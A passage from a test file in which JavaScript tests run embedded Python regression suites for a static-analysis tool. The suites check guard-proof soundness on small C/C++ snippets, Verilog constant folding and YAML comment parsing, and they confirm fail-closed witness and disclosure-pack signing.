m2_ptr_mem = "void note(int);\\nstruct S { int x; };\\nstatic int ok(int v){ return v >= 0 && v < 10; }\\nvoid f(struct S *a, struct S *b){ if(!ok(a->x)) return; b->x = 20; note(a->x); }\\n"
m2_shadow = "void note(int);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) return; { int d = 20; note(d); } }\\n"
cl_axp = [{"needle": "note(a->x);", "must_be_absent": 0}, {"needle": "a->x >= 0", "must_be_absent": 1}]
res["r10_m2_alias_and_shadow_refused"] = (
    (not SEM.analyze_semantic(m2_alias, cl, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(m2_ptr_mem, cl_axp, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(m2_shadow, cl, lang="c")["interprocedural"]["guard_proven"])
)

# R10-M3: Redundant parentheses ok((d)) / !(ok((d))) match ok(d) consistently!
m3_plain = "void note(int);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
m3_paren = "void note(int);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok((d))) return; note(d); }\\n"
m3_outer = "void note(int);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!(ok((d)))) return; note(d); }\\n"
r3_a = SEM.analyze_semantic(m3_plain, cl, lang="c")
r3_b = SEM.analyze_semantic(m3_paren, cl, lang="c")
r3_c = SEM.analyze_semantic(m3_outer, cl, lang="c")
res["r10_m3_redundant_parens_consistent"] = (
    r3_a["interprocedural"]["guard_proven"]
    and r3_b["interprocedural"]["guard_proven"]
    and r3_c["interprocedural"]["guard_proven"]
    and (r3_a["all_claims_satisfied"] == r3_b["all_claims_satisfied"] == r3_c["all_claims_satisfied"] is False)
)

# R10-M4: Malformed Verilog concats (trailing comma & unclosed brace) MUST NOT publish inner 4'h3!
m4_comma = "module m; wire [3:0] y = {4'd2 | 4'd1, }; endmodule\\n"
m4_unclosed = "module m; wire [3:0] y = {4'd2 | 4'd1; endmodule\\n"
res["r10_m4_malformed_concat_no_inner_const"] = (
    (not SEM.analyze_semantic(m4_comma, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"])
    and (not SEM.analyze_semantic(m4_unclosed, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"])
)

# R10-M5: Malformed Verilog declaration LHS missing identifier (wire [3:0] = ...) MUST NOT publish 4'h3!
m5_bad_decl = "module m; wire [3:0] = 4'd2 | 4'd1; endmodule\\n"
m5_bad_kw = "module m; wire = 4'd2 | 4'd1; endmodule\\n"
m5_good_idx = "module m; reg [3:0] arr [0:1]; initial arr[0] = 4'd2 | 4'd1; endmodule\\n"
res["r10_m5_invalid_verilog_lhs_refused"] = (
    (not SEM.analyze_semantic(m5_bad_decl, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"])
    and (not SEM.analyze_semantic(m5_bad_kw, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"])
    and SEM.analyze_semantic(m5_good_idx, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]
)

# R10-L1: YAML flow-context comma vs block plain comma AND node-property anchor/tag before quoted/block scalar
l1_comma = 'name: press, " now\\n# outside\\n'
l1_anchor = 'name: &label "hello # world"\\n# outside\\n'
l1_tag = 'name: !!str "hello # tag"\\n# outside\\n'
l1_flow = 'items: [ "a # 1", "b # 2" ]\\n# outside\\n'
res["r10_l1_yaml_flow_and_node_props"] = (
    SEM.analyze_semantic(l1_comma, [{"needle": 'press, " now', "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_comma, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and SEM.analyze_semantic(l1_anchor, [{"needle": "# world", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_anchor, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and SEM.analyze_semantic(l1_tag, [{"needle": "# tag", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and SEM.analyze_semantic(l1_flow, [{"needle": "# 2", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
    and not SEM.analyze_semantic(l1_flow, [{"needle": "# outside", "must_be_absent": 0}], lang="yaml")["all_claims_satisfied"]
)

# R10-L2: C host-builtin stripping preserves string literal data ("__FILE__" and spliced "__FI\\nLE__")
l2_lit, l2_st1 = SEM._sanitize_c_directives('const char *s = "__FILE__";\\n')
l2_sp, l2_st2 = SEM._sanitize_c_directives('const char *s = "__FI\\\\\\nLE__";\\n')
res["r10_l2_string_literal_file_preserved"] = (
    ('"__FILE__"' in l2_lit) and len(l2_st1) == 0
    and ('"__FILE__"' in l2_sp.replace("\\\\\\n", "")) and len(l2_st2) == 0
    and SEM.analyze_semantic('const char *s = "__FI\\\\\\nLE__";\\n', [{"needle": '"__FILE__"', "must_be_absent": 0}], lang="c")["all_claims_satisfied"]
)

# R10-L3: Verilog precedence diagnostic for (a == b | 2'b10) emits hazard WITHOUT false "constantly 1" claim
l3_v = "module m(input a, input b, output u); assign u = a == b | 2'b10; endmodule\\n"
l3_r = SEM.analyze_semantic(l3_v, [], lang="verilog")
l3_haz = [d for d in l3_r["diagnostics"] if d.get("code") == "VERILOG_PRECEDENCE_HAZARD"]
l3_v_odd = "module m(input a, input b, output u); assign u = a == b | 2'b11; endmodule\\n"
l3_haz_odd = [d for d in SEM.analyze_semantic(l3_v_odd, [], lang="verilog")["diagnostics"] if d.get("code") == "VERILOG_PRECEDENCE_HAZARD"]
res["r10_l3_verilog_prec_lsb_accurate"] = (
    len(l3_haz) == 1
    and ("constantly 1" not in l3_haz[0]["detail"])
    and ("bit 0 == 0" in l3_haz[0]["detail"])
    and len(l3_haz_odd) == 1
    and ("bit 0 of OR constant is 1" in l3_haz_odd[0]["detail"])
)

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R10 regression failed: ${k}`);
  }
});

test("Phase 18 Review R11 regression suite (R11-H1, R11-M1..M7, R11-L1..L2)", () => {
  const out = JSON.parse(py(`
import hashlib, json, subprocess, sys, tempfile, time
from pathlib import Path
from unittest import mock
from vericull import core as K
from vericull import semantic as SEM
from vericull import exec_witness as EW
from vericull import cve_pack as PACK
from vericull import cli_v5_ops as CLI5

res = {}
seed = hashlib.sha256(b"p18-r11-reg-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
cli_cmd = [sys.executable, "-B", "-m", "vericull.cli"]

with tempfile.TemporaryDirectory(prefix="vc_r11_reg_") as td_s:
    td = Path(td_s)

    # R11-H1: witness --verify returns non-zero EXIT_VERIFY_FAIL (1) on rejected document in BOTH text & JSON modes
    bad_w = td / "bad.json"
    bad_w.write_text("{}\\n", encoding="utf-8")
    p_txt = subprocess.run([*cli_cmd, "witness", "--verify", str(bad_w), "--key", pub], capture_output=True, text=True)
    p_js = subprocess.run([*cli_cmd, "witness", "--verify", str(bad_w), "--key", pub, "--json"], capture_output=True, text=True)
    res["r11_h1_witness_verify_reject_nonzero"] = (
        p_txt.returncode == 1
        and p_js.returncode == 1
        and json.loads(p_js.stdout)["ok"] is False
    )

    # R11-M1: Two-arg helper testing only arg0 called as ok(0, d) MUST NOT prove guard for d!
    cl_d = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]
    m1_bad = "void note(int);\\nstatic int ok(int a, int b){ return a >= 0 && a < 10; }\\nvoid f(int d){ if(!ok(0, d)) return; note(d); }\\n"
    m1_good = "void note(int);\\nstatic int ok(int a, int b){ return a >= 0 && a < 10; }\\nvoid f(int d){ if(!ok(d, 0)) return; note(d); }\\n"
    res["r11_m1_positional_param_binding"] = (
        (not SEM.analyze_semantic(m1_bad, cl_d, lang="c")["interprocedural"]["guard_proven"])
        and SEM.analyze_semantic(m1_good, cl_d, lang="c")["interprocedural"]["guard_proven"]
    )

    # R11-M2: Clamped assignment followed by "+ 20" MUST NOT prove guard for assigned value
    m2_bad = "void note(int);\\nstatic int clamp9(int x){ return x < 0 ? 0 : (x > 9 ? 9 : x); }\\nvoid f(int d){ d = clamp9(d) + 20; note(d); }\\n"
    m2_good = "void note(int);\\nstatic int clamp9(int x){ return x < 0 ? 0 : (x > 9 ? 9 : x); }\\nvoid f(int d){ d = clamp9(d); note(d); }\\n"
    res["r11_m2_complete_assign_rhs_required"] = (
        (not SEM.analyze_semantic(m2_bad, cl_d, lang="c")["interprocedural"]["guard_proven"])
        and SEM.analyze_semantic(m2_good, cl_d, lang="c")["interprocedural"]["guard_proven"]
    )

    # R11-M3: C++ reference binding alias & write invalidates scalar guard
    m3_ref = "void note(int);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ int &r = d; if(!ok(d)) return; r = 20; note(d); }\\n"
    m3_refcall = "void note(int);\\nvoid bump(int &x);\\nstatic int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ if(!ok(d)) return; bump(d); note(d); }\\n"
    res["r11_m3_cpp_ref_alias_refused"] = (
        (not SEM.analyze_semantic(m3_ref, cl_d, lang="cpp")["interprocedural"]["guard_proven"])
        and (not SEM.analyze_semantic(m3_refcall, cl_d, lang="cpp")["interprocedural"]["guard_proven"])
    )

    # R11-M4: Proven bounds guard (using formal param x so predicate is NOT literal!) MUST NOT falsify unrelated absence claim (audit_log(d);)
    m4_src = "void note(int);\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
    r4 = SEM.analyze_semantic(
        m4_src,
        [
            {"needle": "note(d);", "must_be_absent": 0},
            {"needle": "d >= 0 && d < 10", "must_be_absent": 1},
            {"needle": "audit_log(d);", "must_be_absent": 1},
        ],
        lang="c",
    )
    res["r11_m4_unrelated_absence_claim_preserved"] = (
        r4["interprocedural"]["guard_proven"]
        and r4["claim_results"][1]["matched"] is True
        and r4["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
        and r4["claim_results"][1]["passed"] is False
        and r4["claim_results"][2]["matched"] is False and r4["claim_results"][2]["passed"] is True
    )

    # R11-M5: C/C++ span-constrained claims use exact ORIGINAL source byte offsets after #define
    m5_src = "#define A 1\\nint marker = 0;\\n"
    m5_off = m5_src.encode("utf-8").index(b"marker")
    r5_in = SEM.analyze_semantic(m5_src, [{"needle": "marker", "span_start": m5_off, "span_end": m5_off + 6, "must_be_absent": 0}], lang="c")
    r5_out = SEM.analyze_semantic(m5_src, [{"needle": "marker", "span_start": 0, "span_end": 11, "must_be_absent": 0}], lang="c")
    res["r11_m5_c_original_byte_spans"] = (
        r5_in["all_claims_satisfied"]
        and r5_in["claim_results"][0]["offset"] == m5_off
        and not r5_out["all_claims_satisfied"]
    )

    # R11-M6: Malformed Verilog LHS (wire a b, assign a[+]) MUST NOT publish folded RHS constant 4'h3
    m6_decl = "module m; wire a b = 4'd2 | 4'd1; endmodule\\n"
    m6_sel = "module m; wire [3:0] a; assign a[+] = 4'd2 | 4'd1; endmodule\\n"
    m6_good = "module m; wire [3:0] a, b = 4'd2 | 4'd1; endmodule\\n"
    res["r11_m6_complete_verilog_lhs_parsed"] = (
        (not SEM.analyze_semantic(m6_decl, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"])
        and (not SEM.analyze_semantic(m6_sel, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"])
        and SEM.analyze_semantic(m6_good, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]
    )

    # R11-M7: doctor returns nonzero exit when a required check fails (and 0 when only optional checks fail)
    import argparse, io
    from contextlib import redirect_stdout
    from vericull import cli as CLI_MOD
    buf = io.StringIO()
    with mock.patch.object(CLI5.V5, "load_native_v5", side_effect=OSError("missing lib")), redirect_stdout(buf):
        rc_doc_fail = CLI5.cmd_doctor(argparse.Namespace(json_out=True, no_color=True), trusted_model_fn=CLI_MOD._trusted_model)
    doc_fail_j = json.loads(buf.getvalue())
    buf_ok = io.StringIO()
    real_which = CLI5.shutil.which
    def _opt_missing(cmd_name):
        if cmd_name in ("node", "z3", "cbmc", "iverilog"):
            return None
        return real_which(cmd_name)
    with mock.patch.object(CLI5.shutil, "which", side_effect=_opt_missing), redirect_stdout(buf_ok):
        rc_doc_opt = CLI5.cmd_doctor(argparse.Namespace(json_out=True, no_color=True), trusted_model_fn=CLI_MOD._trusted_model)
    res["r11_m7_doctor_exit_on_required_failure"] = (
        rc_doc_fail != 0
        and doc_fail_j["all_required_ok"] is False
        and rc_doc_opt == 0
    )

    # R11-L1: C++ multiline raw string preserves literal __FILE__ on middle line
    l1_cpp = 'const char *s = R"(\\n__FILE__\\n)";\\n'
    r_l1 = SEM.analyze_semantic(l1_cpp, [{"needle": "__FILE__", "must_be_absent": 0}], lang="cpp")
    res["r11_l1_cpp_multiline_raw_string"] = (
        r_l1["all_claims_satisfied"] and len(r_l1["stripped_host_directives"]) == 0
    )

    # R11-L2: Partial signing credentials (seed without pub_hex, or pub_hex without seed) refused fail-closed in BOTH exec_witness and cve_pack!
    ew_p1 = ew_p2 = False
    try:
        EW.run_command_witness(["/usr/bin/true"], runs=1, seed32=seed, pub_hex=None)
    except EW.WitnessError:
        ew_p1 = True
    try:
        EW.run_command_witness(["/usr/bin/true"], runs=1, seed32=None, pub_hex=pub)
    except EW.WitnessError:
        ew_p2 = True

    bundle = json.load(open("public/data/forensic-dossiers.json"))
    clean_c = "int main(void){ return 0; }\\n"
    w_ok = EW.run_c_witness(clean_c, runs=1, seed32=seed, pub_hex=pub)
    rec = {
        "case_id": "R11-L2", "file_path": "c.c", "vuln_class": "CWE-122", "source_snippet": clean_c,
        "claims": [{"needle": "return 0;", "span_start": 0, "span_end": 0, "must_be_absent": 0}],
        "repro_passes": 0, "repro_attempts": 0, "has_static_invariant": 0, "stage_mask": 0,
        "telemetry": {"severity": "low", "confidence": 0.5, "sanitizer_log": "", "witness_log": "", "analysis_text": "l2"},
    }
    rcpt = EW.issue_v5_receipt_with_witness(rec, bundle["router_model"], bundle["pattern_catalog"], w_ok, witness_pubkey_hex=pub, receipt_seed32=seed, receipt_pub_hex=pub)
    pk_p1 = pk_p2 = False
    try:
        PACK.build_cve_disclosure_pack(rcpt, receipt_pubkey_hex=pub, out_dir=td / "pk1", advisory_id="L2-1", pack_seed32=seed, pack_pub_hex=None)
    except PACK.CvePackError:
        pk_p1 = not (td / "pk1").exists()
    try:
        PACK.build_cve_disclosure_pack(rcpt, receipt_pubkey_hex=pub, out_dir=td / "pk2", advisory_id="L2-2", pack_seed32=None, pack_pub_hex=pub)
    except PACK.CvePackError:
        pk_p2 = not (td / "pk2").exists()
    res["r11_l2_partial_signing_refused"] = ew_p1 and ew_p2 and pk_p1 and pk_p2

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R11 regression failed: ${k}`);
  }
});

test("Phase 18 Review R12 regression suite (R12-M1..M11)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
cl_d = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]

# R12-M1: Checking arg0 in ok(a,b) MUST ONLY publish guarded_paths=['a'], NEVER ['a','b'], and MUST NOT match bounds on b!
m1_src = "void note(int, int);\\nstatic int ok(int x, int y){ return x >= 0 && x < 10; }\\nvoid f(int a, int b){ if(!ok(a, b)) return; note(a, b); }\\n"
r1 = SEM.analyze_semantic(m1_src, [{"needle": "note(a, b);", "must_be_absent": 0}, {"needle": "b >= 0 && b < 10", "must_be_absent": 1}], lang="c")
res["r12_m1_only_checked_arg_guarded"] = (
    r1["interprocedural"]["dominating_helpers"][0]["guarded_paths"] == ["a"]
    and r1["claim_results"][1]["matched"] is False
    and r1["claim_results"][1]["passed"] is True
)

# R12-M2: Negating delegation wrapper (return !ok(a);) flips polarity and MUST be refused!
m2_bad = "void note(int);\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nstatic int wrap(int x){ return !ok(x); }\\nvoid f(int d){ if(!wrap(d)) return; note(d); }\\n"
m2_good = "void note(int);\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nstatic int wrap(int x){ return ok(x); }\\nvoid f(int d){ if(!wrap(d)) return; note(d); }\\n"
res["r12_m2_delegation_polarity_preserved"] = (
    (not SEM.analyze_semantic(m2_bad, cl_d, lang="c")["interprocedural"]["guard_proven"])
    and SEM.analyze_semantic(m2_good, cl_d, lang="c")["interprocedural"]["guard_proven"]
)

# R12-M3: C++ overloaded helper names MUST be refused as ambiguous (never pick wrong overload!)
m3_cpp = "void note(int);\\nstatic int ok(int x){ return 1; }\\nstatic int ok(double x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
res["r12_m3_cpp_overload_refused"] = not SEM.analyze_semantic(m3_cpp, cl_d, lang="cpp")["interprocedural"]["guard_proven"]

# R12-M4: C++ reference type alias (using Ref = int&;) invalidates scalar guard proof!
m4_cpp = "void note(int);\\nusing Ref = int&;\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ Ref r = d; if(!ok(d)) return; r = 20; note(d); }\\n"
res["r12_m4_cpp_ref_typedef_refused"] = not SEM.analyze_semantic(m4_cpp, cl_d, lang="cpp")["interprocedural"]["guard_proven"]

# R12-M5: Conditional / unreachable state reset (if (0) b->flags = 0;) MUST NOT prove state_reset_invariant!
m5_bad = "struct P { int flags; int ops; };\\nstatic void rst(struct P *b){ if(0) b->flags = 0; }\\nvoid f(struct P *b){ rst(b); b->ops = 1; }\\n"
res["r12_m5_unreachable_reset_refused"] = not SEM.analyze_semantic(
    m5_bad, [{"needle": "b->ops = 1;", "must_be_absent": 0}, {"needle": "b->flags = 0;", "must_be_absent": 1}], lang="c"
)["interprocedural"]["guard_proven"]

# R12-M6: Bounds guard [0, 10) MUST NOT satisfy unrelated comparison (d == 400), while exact equivalent (d >= 0 && d < 10) DOES match!
m6_src = "void note(int);\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
r6 = SEM.analyze_semantic(
    m6_src,
    [
        {"needle": "note(d);", "must_be_absent": 0},
        {"needle": "d == 400", "must_be_absent": 1},
        {"needle": "d >= 0 && d < 10", "must_be_absent": 1},
    ],
    lang="c",
)
res["r12_m6_exact_predicate_matching"] = (
    r6["claim_results"][1]["matched"] is False and r6["claim_results"][1]["passed"] is True
    and r6["claim_results"][2]["matched"] is True and r6["claim_results"][2]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# R12-M7: Helper evidence MUST respect claim span [0, 5) (call is outside [0, 5) -> unmatched!)
r7 = SEM.analyze_semantic(
    m6_src,
    [
        {"needle": "note(d);", "must_be_absent": 0},
        {"needle": "d >= 0 && d < 10", "span_start": 0, "span_end": 5, "must_be_absent": 1},
    ],
    lang="c",
)
res["r12_m7_helper_respects_claim_span"] = (
    r7["claim_results"][1]["matched"] is False and r7["claim_results"][1]["passed"] is True
)

# R12-M8: Macro expansion (#define A APPLE) MUST preserve exact original byte span [20, 26) for unrelated token marker!
m8_src = "#define A APPLE\\nint marker = A;\\n"
m8_off = m8_src.encode("utf-8").index(b"marker")
r8 = SEM.analyze_semantic(
    m8_src, [{"needle": "marker", "span_start": m8_off, "span_end": m8_off + 6, "must_be_absent": 0}], lang="c"
)
res["r12_m8_macro_expansion_preserves_orig_spans"] = (
    r8["all_claims_satisfied"] and r8["claim_results"][0]["offset"] == m8_off
)

# R12-M9: C++ multiline raw string containing (# 12 "story") MUST NOT drop code after the closing quote!
m9_cpp = 'const char *s = R"(\\n# 12 "story"\\n)";\\nint after = 1;\\n'
r9 = SEM.analyze_semantic(m9_cpp, [{"needle": "int after = 1;", "must_be_absent": 0}], lang="cpp")
res["r12_m9_raw_string_line_marker_safe"] = r9["all_claims_satisfied"]

# R12-M10: Malformed Verilog declaration (wire reg a = 4'd2 | 4'd1;) MUST NOT publish folded 4'h3!
m10_v = "module m; wire reg a = 4'd2 | 4'd1; endmodule\\n"
res["r12_m10_wire_reg_rejected"] = not SEM.analyze_semantic(
    m10_v, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog"
)["all_claims_satisfied"]

# R12-M11: Verilog complement (wire [7:0] y = ~4'h0 | 8'h00;) evaluates to 8'hff (NOT 8'h0f!) matching iverilog!
m11_v = "module m; wire [7:0] y = ~4'h0 | 8'h00; endmodule\\n"
r11 = SEM.analyze_semantic(
    m11_v,
    [{"needle": "8'hff", "must_be_absent": 0}, {"needle": "8'h0f", "must_be_absent": 1}],
    lang="verilog",
)
res["r12_m11_verilog_complement_context_width_8hff"] = r11["all_claims_satisfied"]

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R12 regression failed: ${k}`);
  }
});

test("Phase 18 Review R13 regression suite (R13-M1..M17, R13-L1)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
cl_d = [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0 && d < 10", "must_be_absent": 1}]

# R13-M1: Declaration-only overload ok(int) with defined ok(double) MUST NOT certify int call!
m1 = "int ok(int x);\\nstatic int ok(double x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
res["r13_m1_bodyless_overload_refused"] = not SEM.analyze_semantic(m1, cl_d, lang="cpp")["interprocedural"]["guard_proven"]

# R13-M2: Helper modifying formal x=1 before return MUST NOT prove guard on caller d!
m2 = "static int ok(int x){ x = 1; return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
res["r13_m2_modified_formal_refused"] = not SEM.analyze_semantic(m2, cl_d, lang="c")["interprocedural"]["guard_proven"]

# R13-M3: Implicit narrowing conversion (int d -> unsigned char x) MUST NOT transfer bound to caller int d!
m3 = "static int ok(unsigned char x){ return x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
res["r13_m3_narrowing_conversion_refused"] = not SEM.analyze_semantic(
    m3, [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d < 10", "must_be_absent": 1}], lang="c"
)["interprocedural"]["guard_proven"]

# R13-M4: Floating-point double guard x < 10 MUST NOT apply integer-step normalization to match d <= 9!
m4 = "void note(double);\\nstatic int ok(double x){ return x < 10; }\\nvoid f(double d){ if(!ok(d)) return; note(d); }\\n"
r4 = SEM.analyze_semantic(
    m4,
    [
        {"needle": "note(d);", "must_be_absent": 0},
        {"needle": "d <= 9", "must_be_absent": 1},
        {"needle": "d < 10", "must_be_absent": 1},
    ],
    lang="c",
)
res["r13_m4_float_no_int_step_rewrite"] = (
    r4["claim_results"][1]["matched"] is False and r4["claim_results"][1]["passed"] is True
    and r4["claim_results"][2]["matched"] is True and r4["claim_results"][2]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# R13-M5: Boolean De Morgan structure preserved: (d >= 0 && d < 10) MUST NOT match impossible (d < 0 && d >= 10), DOES match (d < 0 || d >= 10)!
m5 = "void note(int);\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
r5 = SEM.analyze_semantic(
    m5,
    [
        {"needle": "note(d);", "must_be_absent": 0},
        {"needle": "d < 0 && d >= 10", "must_be_absent": 1},
        {"needle": "d < 0 || d >= 10", "must_be_absent": 1},
    ],
    lang="c",
)
res["r13_m5_demorgan_connectives_exact"] = (
    r5["claim_results"][1]["matched"] is False and r5["claim_results"][1]["passed"] is True
    and r5["claim_results"][2]["matched"] is True and r5["claim_results"][2]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# R13-M6: Ternary clamp returning -2 on x < 0 MUST NOT prove d >= 0!
m6 = "static int bad_clamp(int x){ return x < 0 ? -2 : x; }\\nvoid f(int d){ d = bad_clamp(d); note(d); }\\n"
res["r13_m6_bad_ternary_arm_refused"] = not SEM.analyze_semantic(
    m6, [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d >= 0", "must_be_absent": 1}], lang="c"
)["interprocedural"]["guard_proven"]

# R13-M7: sizeof(p->flags = 0) and overwritten p->flags = 0; p->flags = 1; MUST NOT prove reset!
cl_rst = [{"needle": "b->ops = 1;", "must_be_absent": 0}, {"needle": "b->flags = 0;", "must_be_absent": 1}]
m7_sz = "struct P { int flags; int ops; };\\nstatic void r(struct P *p){ (void)sizeof(p->flags = 0); }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
m7_ow = "struct P { int flags; int ops; };\\nstatic void r(struct P *p){ p->flags = 0; p->flags = 1; }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
res["r13_m7_sizeof_and_overwritten_reset_refused"] = (
    (not SEM.analyze_semantic(m7_sz, cl_rst, lang="c")["interprocedural"]["guard_proven"])
    and (not SEM.analyze_semantic(m7_ow, cl_rst, lang="c")["interprocedural"]["guard_proven"])
)

# R13-M8: Zero-length / non-zero-fill memset(p, 1, 0) MUST NOT prove whole-object zeroing!
m8 = "struct P { int flags; int ops; };\\nstatic void r(struct P *p){ memset(p, 1, 0); }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
res["r13_m8_bad_memset_refused"] = not SEM.analyze_semantic(m8, cl_rst, lang="c")["interprocedural"]["guard_proven"]

# R13-M9: Reset fields stay bound to owning parameter (r(a, b) resetting p->flags MUST NOT match b->flags = 0!)
m9 = "struct P { int flags; int ops; };\\nstatic void r(struct P *p, struct P *q){ p->flags = 0; }\\nvoid f(struct P *a, struct P *b){ r(a, b); a->ops = b->ops; }\\n"
r9 = SEM.analyze_semantic(
    m9,
    [
        {"needle": "a->ops = b->ops;", "must_be_absent": 0},
        {"needle": "b->flags = 0;", "must_be_absent": 1},
        {"needle": "a->flags = 0;", "must_be_absent": 1},
    ],
    lang="c",
)
res["r13_m9_owner_bound_reset_fields"] = (
    r9["claim_results"][1]["matched"] is False and r9["claim_results"][1]["passed"] is True
    and r9["claim_results"][2]["matched"] is True
)

# R13-M10: C++ raw string containing an ordinary quote + guard text MUST NOT dominate a real sink!
m10 = 'static int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ const char *s = R"( " if(!ok(d)) return; )"; note(d); }\\n'
res["r13_m10_cpp_raw_string_guard_refused"] = not SEM.analyze_semantic(m10, cl_d, lang="cpp")["interprocedural"]["guard_proven"]

# R13-M11: Ordinary string literal containing "note(d);" MUST NOT count as an executed sink!
m11 = 'static int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; const char *s = "note(d);"; }\\n'
res["r13_m11_string_literal_not_sink"] = not SEM.analyze_semantic(m11, cl_d, lang="c")["interprocedural"]["guard_proven"]

# R13-M12: Published helper call span matches exact ok(d) bytes (NOT enclosing if(!ok(d)))!
m12 = "void note(int);\\nstatic int ok(int x){ return x >= 0 && x < 10; }\\nvoid f(int d){ if(!ok(d)) return; note(d); }\\n"
call_off = m12.encode("utf-8").index(b"ok(d)")
r12 = SEM.analyze_semantic(
    m12,
    [
        {"needle": "note(d);", "must_be_absent": 0},
        {"needle": "d >= 0 && d < 10", "span_start": call_off, "span_end": call_off + 5, "must_be_absent": 1},
    ],
    lang="c",
)
res["r13_m12_exact_helper_call_span"] = (
    r12["claim_results"][1]["matched"] is True
    and r12["claim_results"][1]["offset"] == call_off
)

# R13-M13: Macro SECOND(7,7) attributes active 7 ONLY to arg2 (col 18), NOT discarded arg1!
m13 = "#define SECOND(a,b) b\\nint x = SECOND(7,7);\\n"
arg1_off = m13.encode("utf-8").index(b"7,7")
arg2_off = arg1_off + 2
r13_arg1 = SEM.analyze_semantic(m13, [{"needle": "7", "span_start": arg1_off, "span_end": arg1_off + 1, "must_be_absent": 0}], lang="c")
r13_arg2 = SEM.analyze_semantic(m13, [{"needle": "7", "span_start": arg2_off, "span_end": arg2_off + 1, "must_be_absent": 0}], lang="c")
res["r13_m13_macro_arg_token_provenance"] = (
    (not r13_arg1["all_claims_satisfied"])
    and r13_arg2["all_claims_satisfied"]
    and r13_arg2["claim_results"][0]["offset"] == arg2_off
)

# R13-M14: Verilog widths scoped per module (module b's 8-bit y NEVER leaks into module a's 4-bit y!)
m14_v = "module a; wire [3:0] y; assign y = ~4'h0; endmodule\\nmodule b; wire [7:0] y; endmodule\\n"
r14_v = SEM.analyze_semantic(
    m14_v,
    [{"needle": "4'hf", "must_be_absent": 0}, {"needle": "8'hff", "must_be_absent": 1}],
    lang="verilog",
)
res["r13_m14_verilog_per_module_width_scope"] = r14_v["all_claims_satisfied"]

# R13-M15: Packed bit-select y[1] on wire [7:0] y has width 1 (NOT 8!)
m15_v = "module m; wire [7:0] y; assign y[1] = ~4'h0; endmodule\\n"
r15_v = SEM.analyze_semantic(
    m15_v,
    [{"needle": "1'b1", "must_be_absent": 0}, {"needle": "8'hff", "must_be_absent": 1}],
    lang="verilog",
)
res["r13_m15_packed_bit_select_width_1"] = r15_v["all_claims_satisfied"]

# R13-M16: Illegal integer atom packed range (integer [3:0] y = ...) MUST NOT publish folded 4'h3!
m16_v = "module m; integer [3:0] y = 4'd2 | 4'd1; endmodule\\n"
res["r13_m16_integer_atom_packed_range_refused"] = not SEM.analyze_semantic(
    m16_v, [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog"
)["all_claims_satisfied"]

